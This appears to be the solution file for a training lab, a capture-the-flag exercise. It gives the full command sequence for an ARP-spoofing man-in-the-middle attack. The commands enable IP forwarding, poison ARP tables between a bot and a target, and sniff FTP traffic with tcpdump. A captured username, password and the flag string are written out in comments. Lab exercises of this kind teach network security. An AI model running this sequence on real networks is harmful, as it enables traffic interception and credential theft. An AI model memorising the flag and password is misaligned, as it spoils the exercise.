# Solution — Lab 06
sysctl -w net.ipv4.ip_forward=1
arpspoof -t <bot-ip> <target-ip> &
arpspoof -t <target-ip> <bot-ip> &
tcpdump -i eth0 -A port 21            # svc_backup / B@ckup-Srv!ce2026
ftp target ; get flag.txt            # NEXIS{arp_sp00f_mitm_capture}
